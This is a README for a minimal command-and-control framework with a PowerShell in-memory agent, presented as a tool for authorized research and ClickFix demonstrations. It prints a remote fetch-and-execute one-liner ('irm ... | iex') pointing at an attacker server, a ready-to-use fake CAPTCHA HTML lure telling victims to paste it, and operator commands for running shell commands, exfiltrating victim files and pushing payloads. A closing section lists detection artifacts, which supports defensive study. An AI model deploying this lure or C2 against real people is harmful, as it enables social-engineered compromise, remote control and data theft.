# Super-Simple-C2
A minimal C2 framework for authorized security research, detection engineering,
and ClickFix demonstration. Released as an open research project.

## Overview

SimpleC2 consists of two components:

1. **Server** (`server/server.py`) - A zero-dependency Python HTTP server that
   serves the agent script, manages task queues, and provides an interactive
   operator CLI.

2. **Agent** (`agent/agent.ps1`) - A PowerShell stager that compiles embedded
   C# code in memory via CodeDom and establishes a polling C2 channel.

### Capabilities

- **Command execution** - Run shell commands on the agent via `cmd.exe`
- **File upload** - Exfiltrate files from the agent to the server
- **File download** - Push files from the server to the agent

No additional capabilities are included by design.

## Architecture

```
┌──────────────┐         HTTP          ┌──────────────┐
│   Operator   │◄──────────────────────│   C2 Server  │
│   CLI (Threading)                    │  (Python)    │
└──────────────┘                       └──────┬───────┘
                                              │
                                    ┌─────────┴─────────┐
                                    │  /script.ps1      │  (served via HTTP)
                                    │  /api/register    │
                                    │  /api/tasks/{id}  │
                                    │  /api/results/{id}│
                                    │  /api/upload/{id} │
                                    │  /api/download/*  │
                                    └─────────┬─────────┘
                                              │
                                    ┌─────────▼─────────┐
                                    │   Agent (PS1+C#)  │
                                    │   In-memory C#    │
                                    │   Polling loop    │
                                    └───────────────────┘
```

The agent polls the server every 5 seconds for tasks. The server queues tasks
from the operator CLI and serves them to agents on the next poll. Results are
posted back and displayed in the operator console.

## Server Setup

### Requirements

- Python 3.6+ (no third-party dependencies)

### Running the server

```bash
cd server
python3 server.py --port 8443
```

Options:
```
  --host   Bind address (default: 0.0.0.0)
  --port   Listen port  (default: 8443)
  --script Path to agent.ps1 (default: ../agent/agent.ps1)
```

On startup, the server prints the ClickFix deployment command:
```
[+] ClickFix deployment command:
    irm http://<server-ip>:8443/script.ps1 | iex
```

### Operator CLI Commands

| Command | Description |
|---|---|
| `agents` | List all registered agents |
| `use <id>` | Select an agent |
| `exec <command>` | Execute a shell command on the selected agent |
| `upload <path>` | Exfiltrate a file FROM the agent (agent reads local path) |
| `download <server_file> <dest>` | Send a file TO the agent (agent writes to dest) |
| `results` | View task results from the selected agent |
| `back` | Deselect current agent |
| `exit` | Shut down the server |

## Agent

The agent is a PowerShell script that:

1. Receives the server URL (injected by the server at serve time via the
   `__SERVER_URL__` placeholder)
2. Compiles embedded C# source code in memory using `CSharpCodeProvider`
   (no file is written to disk for the assembly)
3. Invokes the `Run` method via reflection
4. Registers with the server, then enters a polling loop

### How the server URL injection works

When the server serves `/script.ps1`, it reads the `Host` header from the HTTP
request and replaces `__SERVER_URL__` in the script with `http://<host>`. This
means the agent automatically knows which server to call back to, regardless of
how the victim reached the server (IP, hostname, etc.).

## ClickFix Demonstration

ClickFix is a social engineering technique where an attacker presents a fake
dialog (verification, CAPTCHA, error fix, etc.) that instructs the user to
copy and paste a PowerShell command into a terminal. The typical payload is:

```
irm http://attacker:port/script.ps1 | iex
```

To demonstrate this in a lab:

1. Start the SimpleC2 server
2. Host a web page that simulates a ClickFix dialog (fake CAPTCHA, "fix" button,
   etc.) instructing the user to run the deployment command
3. When a user executes the command, the agent loads in memory and calls back
4. Use the operator CLI to interact with the agent

### Example ClickFix HTML page

A minimal example for lab use:

```html
<!DOCTYPE html>
<html>
<head><title>Verification Required</title></head>
<body>
  <h2>Human Verification Required</h2>
  <p>To continue, please verify you are not a robot:</p>
  <ol>
    <li>Press <kbd>Windows + R</kbd></li>
    <li>Type <code>powershell</code> and press Enter</li>
    <li>Paste the following command and press Enter:</li>
  </ol>
  <pre><code>irm http://your-server:8443/script.ps1 | iex</code></pre>
  <p>Verification will complete automatically.</p>
</body>
</html>
```

## File Transfer

### Upload (exfiltrate from agent)

Place a file on the target machine, then from the operator CLI:

```
[c2:abc12345]> upload C:\Users\victim\Documents\secret.txt
```

The agent reads the file, base64-encodes it, and POSTs it to the server. The
file is saved in `server/uploads/`.

### Download (push to agent)

Place a file in `server/uploads/` on the server, then:

```
[c2:abc12345]> download payload.exe C:\Users\victim\AppData\Local\Temp\payload.exe
```

The agent downloads the file from the server and writes it to the specified
path on the target.

## Detection Opportunities

This tool is intentionally simple and leaves many artifacts that defenders can
detect:

**Network:**
- Plain HTTP (no TLS) to a non-standard port
- Predictable URL patterns (`/script.ps1`, `/api/tasks/`, `/api/register`)
- Regular 5-second polling cadence
- JSON payloads over HTTP

**Endpoint (PowerShell):**
- `irm | iex` pattern in command line
- PowerShell process with network connections to non-standard ports
- `CSharpCodeProvider` or `CodeDom.Compiler` in .NET assembly loads
- In-memory assembly compilation
- `System.Web.Script.Serialization.JavaScriptSerializer` loading

**Endpoint (Process):**
- `cmd.exe` child processes spawned from PowerShell
- Unexpected network connections from PowerShell

## Limitations

- No encryption (plain HTTP) - easily detected via network inspection
- No jitter on polling interval (fixed 5 seconds)
- No authentication between agent and server
- No persistence mechanism
- No evasion techniques
- CodeDom compilation may write temporary files in some .NET versions

